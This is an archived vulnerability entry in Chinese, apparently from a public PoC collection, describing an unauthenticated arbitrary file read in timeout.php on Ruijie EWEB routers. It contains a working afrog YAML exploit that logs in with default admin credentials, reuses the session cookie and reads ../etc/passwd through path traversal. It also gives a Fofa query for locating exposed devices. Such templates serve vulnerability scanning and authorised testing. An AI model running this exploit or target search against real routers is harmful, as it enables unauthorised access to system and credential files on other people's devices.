---
title: 'ruijie-route-timeout-fileread: 锐捷EWEB路由器 timeout.php 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: 锐捷EWEB路由器
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-route-timeout-fileread.yaml
biupoc_url: https://poc.biu.life/ti/ltffFicK78gXDftkMNvTtTZJGp75cWla940RZQHmism4xXduXZq5FBdN3i3cken5xDN-iabFV6Z3TkclhLi2Fhjrrz5CFeRjKKW_fSWpmlT8Lq7fBbc_OcKR0x5KeS_vGC6zMmLa4HrRiyPTJw
references:
- https://mrxn.net/jswz/ruijieweb-system_pi-timeout-fileread.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7%E8%B7%AF%E7%94%B1%E5%99%A8/%E9%94%90%E6%8D%B7EWEB%E8%B7%AF%E7%94%B1%E5%99%A8timeout.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/ruijieweb-system_pi-timeout-rce.html
- http://cn-sec.com/archives/4354208.html
- https://mrxn.net/jswz/ruijieweb-system_pi-timeout-patchsyslog-rce.html
- https://cn-sec.com/archives/4147832.html
- https://mrxn.net/jswz/ruijieweb-ipam-fileread.html
- https://mrxn.net/jswz/ruijieweb-download-fileread.html
---

# ruijie-route-timeout-fileread: 锐捷EWEB路由器 timeout.php 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ltffFicK78gXDftkMNvTtTZJGp75cWla940RZQHmism4xXduXZq5FBdN3i3cken5xDN-iabFV6Z3TkclhLi2Fhjrrz5CFeRjKKW_fSWpmlT8Lq7fBbc_OcKR0x5KeS_vGC6zMmLa4HrRiyPTJw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：锐捷EWEB路由器
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

锐捷EWEB路由器 timeout.php 任意文件读取漏洞，未经身份验证攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件等等，导致网站处于极度不安全状态。Fofa: title="锐捷网络-EWEB网管系统"

## PoC

```yaml
id: ruijie-route-timeout-fileread

info:
  name: 锐捷EWEB路由器 timeout.php 任意文件读取漏洞
  author: avic123
  severity: high
  verified: true
  description: |
    锐捷EWEB路由器 timeout.php 任意文件读取漏洞，未经身份验证攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件等等，导致网站处于极度不安全状态。
    Fofa: title="锐捷网络-EWEB网管系统"
  reference:
    - https://cn-sec.com/archives/4354208.html
  tags: ruijie,router,rce
  created: 2025/8/11

set:
  hostname: request.url.host

rules:
  r0:
    request:
      method: POST
      path: /ddi/server/login.php
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        username=admin&password=admin?
    expression: >-
      response.status == 200
    output:
      search: '"Set-Cookie: (?P<cookie>.+)".bsubmatch(response.raw_header)'
      cookie_login: search["cookie"]
  r1:
    request:
      method: POST
      path: /system_pi/timeout.php?a=getFile
      headers:
        Content-Type: application/x-www-form-urlencoded
        Cookie: "{{cookie_login}}"
      body: |
        fileName=../etc/passwd
    expression: >-
      response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_ruijie-route-timeout-fileread-锐捷eweb路由器-timeout-php-任意文件读取漏洞.yaml`](../../pocs/2025/2025_ruijie-route-timeout-fileread-锐捷eweb路由器-timeout-php-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-route-timeout-fileread.yaml
- https://mrxn.net/jswz/ruijieweb-system_pi-timeout-fileread.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7%E8%B7%AF%E7%94%B1%E5%99%A8/%E9%94%90%E6%8D%B7EWEB%E8%B7%AF%E7%94%B1%E5%99%A8timeout.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/ruijieweb-system_pi-timeout-rce.html
- http://cn-sec.com/archives/4354208.html
- https://mrxn.net/jswz/ruijieweb-system_pi-timeout-patchsyslog-rce.html
- https://cn-sec.com/archives/4147832.html
- https://mrxn.net/jswz/ruijieweb-ipam-fileread.html
- https://mrxn.net/jswz/ruijieweb-download-fileread.html
